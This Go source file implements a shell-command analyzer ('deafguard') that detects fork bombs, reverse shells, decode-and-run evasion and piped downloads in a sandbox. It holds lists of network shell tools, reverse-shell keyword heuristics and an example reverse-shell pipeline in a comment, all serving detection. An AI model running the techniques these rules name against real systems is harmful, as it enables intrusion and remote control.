package deafguard

import (
	"path"
	"regexp"
	"slices"
	"strings"
)

// maxDepth bounds nested command strings ($(...), sh -c, eval, ssh); deeper
// nesting is treated as hiding.
const maxDepth = 8

const sandboxHome = "/root"

type analyzer struct {
	cwd   string
	depth int
	vars  map[string]string
	worst *finding
	// payload marks code being written to a file rather than run: exploit
	// payloads for the target legitimately carry reverse shells and encoded
	// stagers, so only what the code would do to this sandbox counts.
	payload bool
	// written maps the files this command line writes to what they will
	// contain, so that running one of them later in the line is inspected.
	written map[string]content
}

type content struct {
	decoded bool
	text    string
}

// cmdContext carries what a command reads on standard input.
type cmdContext struct {
	pipe pipeline
	idx  int
	cmd  *simpleCommand
}

var (
	assignment  = regexp.MustCompile(`^([A-Za-z_][A-Za-z0-9_]*)(\[[^]]*\])?\+?=`)
	varRef      = regexp.MustCompile(`\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)`)
	stringLit   = regexp.MustCompile(`"((?:[^"\\]|\\.)*)"|'((?:[^'\\]|\\.)*)'`)
	stringList  = regexp.MustCompile(`\[\s*(?:"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*')(?:\s*,\s*(?:"(?:[^"\\]|\\.)*"|'(?:[^'\\]|\\.)*'))*\s*,?\s*\]`)
	escapeSeq   = regexp.MustCompile(`\\(x[0-9a-fA-F]|[0-7]{1,3}|u[0-9a-fA-F])`)
	skipWords   = []string{"if", "then", "elif", "else", "fi", "do", "done", "while", "until", "time", "!", "{", "}", "esac", "coproc"}
	headerWords = []string{"for", "select", "case", "function", "[[", "]]", "in"}
)

func newAnalyzer(cwd string) *analyzer {
	a := &analyzer{vars: map[string]string{}, written: map[string]content{}}
	if strings.HasPrefix(cwd, "/") {
		a.cwd = path.Clean(cwd)
	}
	return a
}

func (a *analyzer) add(f finding) {
	if a.worst == nil || f.action.severity() > a.worst.action.severity() {
		a.worst = &f
	}
}

func (a *analyzer) script(src string, strict bool) {
	if a.depth > maxDepth {
		a.add(block(CategoryEvasion, RiskHigh, "Commands nested too deeply to inspect"))
		return
	}
	a.forkBomb(src)
	pipes, err := parseShell(src)
	if err != nil {
		if strict {
			a.add(block(CategoryEvasion, RiskHigh, "Command line could not be parsed"))
		}
		return
	}
	for _, p := range pipes {
		a.pipeline(p)
	}
}

func (a *analyzer) nested(src string, strict bool) {
	saved := a.cwd
	a.depth++
	a.script(src, strict)
	a.depth--
	a.cwd = saved
}

func (a *analyzer) forkBomb(src string) {
	for _, m := range funcDef.FindAllStringSubmatch(src, -1) {
		name := regexp.QuoteMeta(m[1])
		self := regexp.MustCompile(`(^|[^A-Za-z0-9_])` + name + `\s*\|\s*` + name + `\s*&`)
		if self.MatchString(m[2]) {
			a.add(block(CategoryNetworkDos, RiskCritical, "Fork bomb"))
		}
	}
}

func (a *analyzer) pipeline(p pipeline) {
	a.pipelineRules(p)
	for i := range p.cmds {
		a.command(cmdContext{pipe: p, idx: i, cmd: &p.cmds[i]})
	}
}

// pipelineRules catches reverse shells built from several stages, such as
// "cat f | sh -i 2>&1 | nc host port > f".
func (a *analyzer) pipelineRules(p pipeline) {
	var shell, network bool
	for _, c := range p.cmds {
		args := a.strip(c.words, false)
		if len(args) == 0 {
			continue
		}
		name, ok := commandName(args[0])
		if !ok {
			continue
		}
		shell = shell || slices.Contains(shells, name)
		network = network || slices.Contains([]string{"nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "telnet", "socat"}, name) ||
			(name == "openssl" && len(args) > 1 && args[1].text == "s_client")
	}
	if shell && network && len(p.cmds) > 1 {
		a.add(warn(CategoryReverseShellExfil, RiskHigh, "Shell connected to a network pipe"))
	}
}

func (a *analyzer) command(ctx cmdContext) {
	c := ctx.cmd
	for _, w := range c.words {
		for _, s := range w.subs {
			a.nested(s, true)
		}
	}
	for _, r := range c.redirs {
		a.redirect(r)
	}
	args := a.strip(c.words, true)
	if len(args) > 0 {
		a.exec(args, ctx)
	}
	a.recordWrites(ctx, args)
}

var scriptLike = regexp.MustCompile(`\.(sh|bash|zsh|ksh|py|pl|rb|php|js|mjs|cjs|lua)$`)

// recordWrites remembers what a command writes to files: decoded data, or the
// literal text of echo, printf or a heredoc.
func (a *analyzer) recordWrites(ctx cmdContext, args []word) {
	var targets []word
	for _, r := range ctx.cmd.redirs {
		if r.op == ">" || r.op == ">>" || r.op == ">|" || r.op == "&>" {
			targets = append(targets, r.target)
		}
	}
	name := ""
	if len(args) > 0 {
		name, _ = commandName(args[0])
		if name == "tee" {
			targets = append(targets, parseArgs(args[1:], "").pos...)
		}
	}
	if len(targets) == 0 {
		return
	}
	c := content{}
	for _, st := range ctx.pipe.cmds[:ctx.idx+1] {
		sargs := a.strip(st.words, false)
		if len(sargs) == 0 {
			continue
		}
		n, _ := commandName(sargs[0])
		switch {
		case slices.Contains(decoders, n) || ((n == "printf" || n == "echo") && hasEscapes(sargs[1:])):
			c = content{decoded: true}
		case n == "echo" || n == "printf":
			c.text = joinWords(parseArgs(sargs[1:], "").pos)
		case n == "cat":
			for _, r := range st.redirs {
				if r.doc != nil {
					c.text = r.doc.body
				}
			}
		}
	}
	for _, t := range targets {
		for _, p := range a.resolve(t) {
			script := scriptLike.MatchString(p) || strings.HasPrefix(c.text, "#!")
			switch {
			case c.decoded && script:
				a.add(block(CategoryEvasion, RiskHigh, "Decoded data written to a script"))
			case c.text != "" && script:
				a.fileContent(p, c.text)
			}
			if c.decoded || c.text != "" {
				a.written[p] = c
			}
		}
	}
}

// runWritten inspects a file run by path if this command line wrote it.
func (a *analyzer) runWritten(w word, lang string) {
	for _, p := range a.resolve(w) {
		c, ok := a.written[p]
		switch {
		case !ok:
		case c.decoded:
			a.add(block(CategoryEvasion, RiskHigh, "Running a file written from decoded data"))
		case lang == "shell":
			a.nested(c.text, false)
		default:
			a.code(lang, c.text)
		}
	}
}

func (a *analyzer) redirect(r redirect) {
	for _, s := range r.target.subs {
		a.nested(s, true)
	}
	if r.doc != nil {
		if !r.doc.quoted {
			for _, s := range nestedSubs(r.doc.body) {
				a.nested(s, true)
			}
		}
		return
	}
	if f, ok := wordFinding(r.target.text); ok {
		a.add(f)
	}
	switch r.op {
	case ">", ">>", ">|", "&>", "&>>", "<>":
		a.writeTo(r.target)
	case ">&":
		if strings.Trim(r.target.text, "0123456789-") != "" {
			a.writeTo(r.target)
		}
	}
}

// strip drops control-structure keywords and variable assignments in front of
// a command. With record set, literal assignments are remembered so later
// expansions of those variables can be resolved.
func (a *analyzer) strip(words []word, record bool) []word {
	for len(words) > 0 {
		t := words[0].text
		switch {
		case slices.Contains(skipWords, t):
			words = words[1:]
		case slices.Contains(headerWords, t):
			return nil
		case assignment.MatchString(t):
			if record {
				a.assign(words[0])
			}
			words = words[1:]
		default:
			return words
		}
	}
	return nil
}

func (a *analyzer) assign(w word) {
	m := assignment.FindStringSubmatch(w.text)
	if m == nil {
		return
	}
	if val, ok := a.expand(word{text: w.text[len(m[0]):], literal: w.literal}); ok {
		a.vars[m[1]] = val
	} else {
		delete(a.vars, m[1])
	}
}

// expand substitutes variables assigned earlier in the same command line and
// reports whether nothing unknown is left.
func (a *analyzer) expand(w word) (string, bool) {
	if w.literal {
		return w.text, true
	}
	out := varRef.ReplaceAllStringFunc(w.text, func(ref string) string {
		m := varRef.FindStringSubmatch(ref)
		name := m[1] + m[2]
		if v, ok := a.vars[name]; ok {
			return v
		}
		if name == "HOME" {
			return sandboxHome
		}
		return ref
	})
	return out, len(w.subs) == 0 && !strings.ContainsAny(out, "$`*?[{")
}

// commandName returns the name of the program a command word runs, or false
// when that name is only known at run time.
func commandName(w word) (string, bool) {
	t := w.text
	slash := strings.LastIndex(t, "/")
	if !w.literal && slash < w.dynEnd {
		return "", false
	}
	if name := t[slash+1:]; name != "" {
		return name, true
	}
	return "", w.literal
}

func (a *analyzer) exec(args []word, ctx cmdContext) {
	for _, w := range args {
		if f, ok := wordFinding(w.text); ok {
			a.add(f)
		}
	}
	name, ok := commandName(args[0])
	if !ok {
		if v, resolved := a.expand(args[0]); resolved {
			a.nested(v+" "+joinWords(args[1:]), true)
			return
		}
		a.add(block(CategoryEvasion, RiskHigh, "Command name is built at run time"))
		return
	}
	if name == "" {
		return
	}
	if strings.Contains(args[0].text, "/") {
		a.runWritten(args[0], "shell")
	}
	a.commandRules(name, args)
	if rest := a.dispatch(name, args, ctx); rest != nil {
		a.exec(rest, ctx)
	}
}

func joinWords(ws []word) string {
	parts := make([]string, len(ws))
	for i, w := range ws {
		parts[i] = w.text
	}
	return strings.Join(parts, " ")
}

type wrapSpec struct {
	short string
	long  []string
	skip  int
}

var wrappers = map[string]wrapSpec{
	"sudo":         {short: "ugCDhprtTUR", long: []string{"--user", "--group", "--chdir", "--prompt", "--role", "--type", "--host", "--other-user", "--close-from"}},
	"doas":         {short: "uC"},
	"nohup":        {},
	"exec":         {short: "a"},
	"builtin":      {},
	"nice":         {short: "n", long: []string{"--adjustment"}},
	"ionice":       {short: "cnpPu", long: []string{"--class", "--classdata", "--pid", "--pgid", "--uid"}},
	"stdbuf":       {short: "ioe", long: []string{"--input", "--output", "--error"}},
	"setsid":       {},
	"unbuffer":     {},
	"chronic":      {},
	"catchsegv":    {},
	"caffeinate":   {},
	"torsocks":     {short: "uaPp"},
	"tsocks":       {},
	"proxychains":  {short: "f"},
	"proxychains4": {short: "f"},
	"rlwrap":       {short: "bCDfHlopPqsStwz"},
	"time":         {short: "fo", long: []string{"--format", "--output"}},
	"timeout":      {short: "sk", long: []string{"--signal", "--kill-after"}, skip: 1},
	"chrt":         {skip: 1},
	"taskset":      {skip: 1},
	"faketime":     {skip: 1},
	"strace":       {short: "abeEIoOpPsSuUX"},
	"ltrace":       {short: "aeEnoOpsSuwx"},
	"firejail":     {},
	"systemd-run":  {short: "puEMH", long: []string{"--unit", "--property", "--setenv", "--uid", "--gid", "--working-directory"}},
	"sshpass":      {short: "pfdP"},
	"doit":         {},
}

func unwrap(args []word, spec wrapSpec) []word {
	i := 1
	for i < len(args) {
		t := args[i].text
		if t == "--" {
			i++
			break
		}
		if strings.HasPrefix(t, "--") {
			if !strings.Contains(t, "=") && slices.Contains(spec.long, t) {
				i++
			}
			i++
			continue
		}
		if strings.HasPrefix(t, "-") && len(t) > 1 {
			cluster := t[1:]
			for k, ch := range cluster {
				if strings.ContainsRune(spec.short, ch) {
					if k == len(cluster)-1 {
						i++
					}
					break
				}
			}
			i++
			continue
		}
		break
	}
	i += spec.skip
	if i >= len(args) {
		return nil
	}
	return args[i:]
}

// dispatch handles commands that run other commands. It returns the wrapped
// command for exec to inspect, or nil.
func (a *analyzer) dispatch(name string, args []word, ctx cmdContext) []word {
	switch {
	case slices.Contains(shells, name):
		a.shell(name, args, ctx)
	case pythonName.MatchString(name) || versionedBin.MatchString(name):
		a.interpreter(name, args, ctx)
	case slices.Contains([]string{"awk", "gawk", "mawk", "nawk"}, name):
		p := parseArgs(args[1:], "fvF", "--file", "--assign", "--field-separator")
		if !p.has("-f", "--file") && len(p.pos) > 0 {
			a.code("awk", p.pos[0].text)
		}
	case name == "eval":
		a.evalText(args[1:], "eval")
	case name == "source" || name == ".":
		if len(args) > 1 {
			t := args[1].text
			if t == "/dev/stdin" || t == "-" || strings.HasPrefix(t, "/dev/fd/") || strings.HasPrefix(t, "/proc/self/fd/") || len(args[1].subs) > 0 {
				a.add(block(CategoryEvasion, RiskHigh, "Sourcing generated input"))
			}
			a.runWritten(args[1], "shell")
		}
	case name == "alias":
		for _, w := range args[1:] {
			if _, v, ok := strings.Cut(w.text, "="); ok {
				a.nested(v, false)
			}
		}
	case name == "trap":
		if len(args) > 1 {
			a.evalText(args[1:2], "trap")
		}
	case slices.Contains([]string{"export", "declare", "typeset", "local", "readonly"}, name):
		for _, w := range args[1:] {
			a.assign(w)
		}
	case name == "cd" || name == "pushd":
		a.cd(args)
	case name == "command":
		if p := parseArgs(args[1:], ""); p.has("-v", "-V") {
			return nil
		}
		return unwrap(args, wrapSpec{})
	case name == "env":
		return a.env(args)
	case name == "su" || name == "runuser" || name == "script" || name == "flock" || name == "sg":
		return a.withCommandFlag(name, args)
	case name == "watch":
		p := parseArgs(args[1:], "nqd", "--interval")
		if p.has("-x", "--exec") {
			return p.pos
		}
		if len(p.pos) > 0 {
			a.nested(joinWords(p.pos), true)
		}
	case name == "xargs":
		return a.xargs(args)
	case name == "busybox" || name == "toybox":
		if len(args) > 1 && !strings.HasPrefix(args[1].text, "-") {
			return args[1:]
		}
	case name == "ssh":
		p := parseArgs(args[1:], "BbcDEeFIiJLlmOopQRSWw")
		if len(p.pos) > 1 {
			a.nested(joinWords(p.pos[1:]), false)
		}
	case slices.Contains([]string{"vi", "vim", "nvim", "view", "ex", "rvim"}, name):
		p := parseArgs(args[1:], "cSTuUiwW", "--cmd")
		cmds := p.val("-c", "--cmd")
		for _, w := range p.pos {
			if strings.HasPrefix(w.text, "+") {
				cmds = append(cmds, w.text[1:])
			}
		}
		for _, c := range cmds {
			if rest, ok := strings.CutPrefix(strings.TrimLeft(c, ": "), "!"); ok {
				a.nested(rest, false)
			}
		}
	default:
		if spec, ok := wrappers[name]; ok {
			return unwrap(args, spec)
		}
	}
	return nil
}

func (a *analyzer) cd(args []word) {
	if len(args) < 2 {
		a.cwd = sandboxHome
		return
	}
	target, ok := a.expand(args[len(args)-1])
	switch {
	case !ok || target == "-":
		a.cwd = ""
	case strings.HasPrefix(target, "/"):
		a.cwd = path.Clean(target)
	case strings.HasPrefix(target, "~"):
		a.cwd = path.Join(sandboxHome, target[1:])
	case a.cwd != "":
		a.cwd = path.Join(a.cwd, target)
	}
}

func (a *analyzer) env(args []word) []word {
	i := 1
	for i < len(args) {
		t := args[i].text
		switch {
		case t == "-S" || t == "--split-string":
			if i+1 < len(args) {
				a.nested(args[i+1].text+" "+joinWords(args[i+2:]), true)
			}
			return nil
		case strings.HasPrefix(t, "--split-string="):
			a.nested(strings.TrimPrefix(t, "--split-string=")+" "+joinWords(args[i+1:]), true)
			return nil
		case t == "-u" || t == "-C" || t == "--unset" || t == "--chdir":
			i += 2
		case t == "--":
			i++
		case strings.HasPrefix(t, "-"):
			i++
		case assignment.MatchString(t):
			a.assign(args[i])
			i++
		default:
			return args[i:]
		}
	}
	return nil
}

// withCommandFlag handles commands that take a shell command string with -c.
func (a *analyzer) withCommandFlag(name string, args []word) []word {
	for i := 1; i < len(args); i++ {
		t := args[i].text
		cluster := strings.HasPrefix(t, "-") && !strings.HasPrefix(t, "--") && strings.HasSuffix(t, "c")
		if (cluster || t == "--command") && i+1 < len(args) {
			a.evalText(args[i+1:i+2], name+" -c")
			return nil
		}
		if v, ok := strings.CutPrefix(t, "--command="); ok {
			a.evalText([]word{{text: v, literal: args[i].literal, dynEnd: args[i].dynEnd}}, name+" -c")
			return nil
		}
	}
	switch name {
	case "runuser":
		return unwrap(args, wrapSpec{short: "ugGsw"})
	case "flock":
		return unwrap(args, wrapSpec{short: "wE", skip: 1})
	case "sg":
		if len(args) > 2 {
			a.nested(joinWords(args[2:]), true)
		}
	}
	return nil
}

func (a *analyzer) xargs(args []word) []word {
	replace := ""
	i := 1
	for i < len(args) {
		t := args[i].text
		switch {
		case t == "--":
			i++
		case t == "-I" && i+1 < len(args):
			replace = args[i+1].text
			i += 2
			continue
		case strings.HasPrefix(t, "-I"):
			replace = t[2:]
		case t == "-i" || t == "--replace":
			replace = "{}"
		case strings.HasPrefix(t, "-i"):
			replace = t[2:]
		case strings.HasPrefix(t, "--replace="):
			replace = strings.TrimPrefix(t, "--replace=")
		case slices.Contains([]string{"-a", "-d", "-E", "-L", "-n", "-P", "-s", "--arg-file", "--delimiter", "--max-args", "--max-procs", "--max-chars", "--max-lines"}, t):
			i += 2
			continue
		case strings.HasPrefix(t, "-"):
		default:
			return a.xargsCommand(args[i:], replace)
		}
		i++
	}
	return nil
}

func (a *analyzer) xargsCommand(cmd []word, replace string) []word {
	name, _ := commandName(cmd[0])
	if replace != "" && strings.Contains(cmd[0].text, replace) {
		a.add(block(CategoryEvasion, RiskHigh, "Command name taken from input"))
		return nil
	}
	if slices.Contains(shells, name) || name == "eval" {
		p := parseArgs(cmd[1:], "oO")
		takesCode := name == "eval" || slices.ContainsFunc(p.opts, func(o string) bool { return o == "-c" })
		codeFromInput := len(p.pos) == 0 || (replace != "" && strings.Contains(p.pos[0].text, replace))
		if takesCode && codeFromInput {
			a.add(block(CategoryEvasion, RiskHigh, "Shell code taken from input"))
			return nil
		}
	}
	return cmd
}

// evalText inspects text that a builtin or option runs as shell code.
func (a *analyzer) evalText(ws []word, what string) {
	parts := make([]string, 0, len(ws))
	hasSub := false
	for _, w := range ws {
		v, _ := a.expand(w)
		hasSub = hasSub || len(w.subs) > 0
		parts = append(parts, v)
	}
	text := strings.Join(parts, " ")
	if hasSub {
		a.add(block(CategoryEvasion, RiskHigh, "Output of a command is run as code by "+what))
	}
	a.nested(text, true)
}

func (a *analyzer) shell(name string, args []word, ctx cmdContext) {
	var cflag, sflag bool
	i := 1
loop:
	for i < len(args) {
		t := args[i].text
		switch {
		case t == "--" || t == "-":
			i++
			break loop
		case t == "--rcfile" || t == "--init-file":
			i += 2
		case strings.HasPrefix(t, "--"):
			i++
		case (strings.HasPrefix(t, "-") || strings.HasPrefix(t, "+")) && len(t) > 1:
			cflag = cflag || strings.ContainsRune(t[1:], 'c')
			sflag = sflag || strings.ContainsRune(t[1:], 's')
			if strings.ContainsAny(t[1:], "oO") {
				i++
			}
			i++
		default:
			break loop
		}
	}
	pos := args[min(i, len(args)):]
	switch {
	case cflag && len(pos) > 0:
		a.evalText(pos[:1], name+" -c")
	case cflag:
	case len(pos) > 0 && !sflag:
		a.runWritten(pos[0], "shell")
	default:
		a.stdin("shell", ctx)
	}
}

func (a *analyzer) interpreter(name string, args []word, ctx cmdContext) {
	lang := name
	switch {
	case pythonName.MatchString(name):
		lang = "python"
	case strings.HasPrefix(name, "node"):
		lang = "node"
	default:
		lang = strings.TrimRight(name, "0123456789.")
		if lang == "luajit" {
			lang = "lua"
		}
	}
	var code []string
	script := false
	for i := 1; i < len(args) && !script; i++ {
		t := args[i].text
		next := func() string {
			if i+1 < len(args) {
				i++
				return args[i].text
			}
			return ""
		}
		switch {
		case t == "-":
		case lang == "node" && (t == "-e" || t == "--eval" || t == "-p" || t == "--print"):
			code = append(code, next())
		case lang == "node" && (strings.HasPrefix(t, "--eval=") || strings.HasPrefix(t, "--print=")):
			_, v, _ := strings.Cut(t, "=")
			code = append(code, v)
		case strings.HasPrefix(t, "--"):
		case strings.HasPrefix(t, "-") && len(t) > 1:
			c, done := codeOption(lang, t[1:], next)
			if c != "" || done {
				code = append(code, c)
			}
			if done && c == "" {
				return
			}
		default:
			script = true
		}
	}
	switch {
	case len(code) > 0:
		a.code(lang, strings.Join(code, "\n"))
	case script:
		for _, w := range args[1:] {
			if !strings.HasPrefix(w.text, "-") {
				a.runWritten(w, lang)
				break
			}
		}
	default:
		a.stdin(lang, ctx)
	}
}

// codeOption reads one option cluster of an interpreter. It returns inline
// code, or done when the cluster runs a module or file instead.
func codeOption(lang, cluster string, next func() string) (string, bool) {
	codeFlags := map[string]string{"python": "c", "perl": "eE", "ruby": "e", "php": "rBRFE", "lua": "e"}[lang]
	valueFlags := map[string]string{"python": "WXQ", "perl": "iIlMmx0dD", "ruby": "rICTEFxW", "php": "cdfzt", "lua": "l"}[lang]
	for k, ch := range cluster {
		rest := cluster[k+1:]
		switch {
		case strings.ContainsRune(codeFlags, ch):
			if rest != "" {
				return rest, false
			}
			return next(), false
		case lang == "python" && ch == 'm', lang == "php" && ch == 'f':
			return "", true
		case strings.ContainsRune(valueFlags, ch):
			if rest == "" {
				next()
			}
			return "", false
		}
	}
	return "", false
}

var (
	execPrimitives   = []string{"os.system", "subprocess", "os.popen", "os.exec", "pty.spawn", "system(", "exec(", "execsync", "spawnsync", "child_process", "shell_exec", "passthru", "popen", "proc_open", "os.execute", "io.popen", "%x(", "qx", "kernel.exec", "spawn("}
	decodePrimitives = []string{"b64decode", "base64", "decodebytes", "fromhex", "codecs.decode", "zlib.decompress", "marshal.loads", "atob(", "decode_base64", "unpack(", "pack(", "gzinflate", "str_rot13", "fromcharcode", "chr(", "bytes.fromhex"}
	evalPrimitives   = []string{"exec(", "eval(", "compile(", "assert(", "create_function", "function(", "instance_eval", "loadstring(", "load("}
	writePrimitives  = []string{"open(", "write", "fopen", "file_put_contents", "appendfile", "writefile"}
)

func containsAny(s string, subs []string) bool {
	return slices.ContainsFunc(subs, func(sub string) bool { return strings.Contains(s, sub) })
}

// code inspects inline interpreter source.
func (a *analyzer) code(lang, src string) {
	low := strings.ToLower(src)
	shellRef := strings.Contains(low, "/bin/sh") || strings.Contains(low, "/bin/bash") || strings.Contains(low, "cmd.exe")
	var reverse bool
	switch lang {
	case "python":
		reverse = strings.Contains(low, "socket") && strings.Contains(low, "connect") &&
			(strings.Contains(low, "dup2") || strings.Contains(low, "pty.spawn") || shellRef || strings.Contains(low, "subprocess"))
	case "perl", "lua":
		reverse = strings.Contains(low, "socket") && strings.Contains(low, "connect") && (shellRef || strings.Contains(low, "exec"))
	case "ruby":
		reverse = strings.Contains(low, "tcpsocket") && (shellRef || containsAny(low, []string{"exec", "spawn", "system", "popen"}))
	case "php":
		reverse = (strings.Contains(low, "fsockopen") || strings.Contains(low, "stream_socket_client")) &&
			(shellRef || containsAny(low, []string{"exec", "system", "passthru", "popen"}))
	case "node":
		reverse = (strings.Contains(low, "net.socket") || strings.Contains(low, "net.connect") || strings.Contains(low, "createconnection") ||
			strings.Contains(low, "require('net')") || strings.Contains(low, `require("net")`)) &&
			(shellRef || strings.Contains(low, "child_process") || strings.Contains(low, "spawn"))
	}
	if reverse && !a.payload {
		a.add(warn(CategoryReverseShellExfil, RiskHigh, "Reverse shell in "+lang+" code"))
	}
	runs := containsAny(low, execPrimitives) || (lang == "awk" && (strings.Contains(low, "system") || strings.Contains(low, "|")))
	if !a.payload && containsAny(low, decodePrimitives) && (runs || containsAny(low, evalPrimitives)) {
		a.add(block(CategoryEvasion, RiskHigh, "Code decodes data and runs it"))
	}
	if f, ok := wordFinding(src); ok {
		a.add(f)
	}
	literals := codeStrings(src)
	if runs {
		for _, s := range literals {
			a.nested(s, false)
		}
	}
	if containsAny(low, writePrimitives) {
		for _, s := range literals {
			for _, c := range a.resolve(word{text: s, literal: true}) {
				if f, ok := sensitiveWrite(c); ok {
					a.add(f)
				}
			}
		}
	}
}

// codeStrings returns the string literals in source code, plus the literals of
// each list joined with spaces, which is how ["rm", "-rf", "/"] runs.
func codeStrings(src string) []string {
	unquote := func(m []string) string {
		s := m[1] + m[2]
		return strings.NewReplacer(`\"`, `"`, `\'`, `'`, `\\`, `\`, `\n`, "\n", `\t`, "\t").Replace(s)
	}
	var out []string
	for _, m := range stringLit.FindAllStringSubmatch(src, -1) {
		out = append(out, unquote(m))
	}
	for _, list := range stringList.FindAllString(src, -1) {
		var parts []string
		for _, m := range stringLit.FindAllStringSubmatch(list, -1) {
			parts = append(parts, unquote(m))
		}
		out = append(out, strings.Join(parts, " "))
	}
	return out
}

var (
	decoders = []string{"base64", "base32", "basenc", "xxd", "uudecode", "rev", "tr", "zcat", "gunzip", "gzip", "bzip2", "bunzip2", "bzcat", "xz", "unxz", "xzcat", "lzma", "unlzma", "zstd", "unzstd", "zstdcat", "brotli", "openssl", "iconv"}
	fetchers = []string{"curl", "wget", "nc", "ncat", "netcat", "telnet", "socat", "fetch", "aria2c"}
)

// stdin inspects what a shell or interpreter reads on standard input.
func (a *analyzer) stdin(lang string, ctx cmdContext) {
	if ctx.cmd == nil {
		return
	}
	run := func(text string) {
		if lang == "shell" {
			a.nested(text, true)
		} else {
			a.code(lang, text)
		}
	}
	for _, r := range ctx.cmd.redirs {
		switch {
		case r.doc != nil:
			run(r.doc.body)
			return
		case r.op == "<<<":
			if !r.target.literal {
				if _, ok := a.expand(r.target); !ok || len(r.target.subs) > 0 {
					a.add(block(CategoryEvasion, RiskHigh, "Generated text fed to "+lang))
				}
			}
			run(r.target.text)
			return
		case r.op == "<":
			return
		}
	}
	if ctx.idx == 0 {
		return
	}
	var producers []string
	for _, c := range ctx.pipe.cmds[:ctx.idx] {
		args := a.strip(c.words, false)
		if len(args) == 0 {
			continue
		}
		name, ok := commandName(args[0])
		if !ok {
			a.add(block(CategoryEvasion, RiskHigh, "Generated text piped into "+lang))
			return
		}
		switch {
		case slices.Contains(decoders, name) || (name == "printf" && hasEscapes(args[1:])) || (name == "echo" && hasEscapes(args[1:])):
			a.add(block(CategoryEvasion, RiskHigh, "Decoded data piped into "+lang))
			return
		case slices.Contains(shells, name) || pythonName.MatchString(name) || versionedBin.MatchString(name):
			a.add(block(CategoryEvasion, RiskHigh, "Generated code piped into "+lang))
			return
		case slices.Contains(fetchers, name):
			a.add(warn(CategoryEvasion, RiskHigh, "Downloaded script piped into "+lang))
			return
		case name == "echo" || name == "printf":
			p := parseArgs(args[1:], "")
			producers = append(producers, joinWords(p.pos))
		case name == "cat":
			for _, r := range c.redirs {
				if r.doc != nil {
					producers = append(producers, r.doc.body)
				}
			}
		}
	}
	if len(producers) == 0 {
		a.add(warn(CategoryEvasion, RiskMedium, "Content piped into "+lang+" cannot be inspected"))
		return
	}
	for _, p := range producers {
		run(p)
	}
}

func hasEscapes(ws []word) bool {
	return slices.ContainsFunc(ws, func(w word) bool {
		return escapeSeq.MatchString(w.text)
	})
}

// resolve turns a path word into the absolute paths it may name.
func (a *analyzer) resolve(w word) []string {
	t := w.text
	if !w.literal {
		if v, ok := a.expand(w); ok {
			t = v
		}
	}
	for _, home := range []string{"~", "$HOME", "${HOME}"} {
		if t == home || strings.HasPrefix(t, home+"/") {
			t = sandboxHome + t[len(home):]
		}
	}
	switch {
	case t == "":
		return nil
	case strings.HasPrefix(t, "/"):
		return []string{path.Clean(t)}
	case a.cwd != "":
		return []string{path.Join(a.cwd, t)}
	case strings.HasPrefix(t, "../"):
		return []string{path.Clean(t), path.Clean("/" + strings.TrimLeft(t, "./"))}
	}
	return []string{path.Clean(t)}
}

func (a *analyzer) writeTo(w word) {
	for _, c := range a.resolve(w) {
		if f, ok := sensitiveWrite(c); ok {
			a.add(f)
		}
	}
}
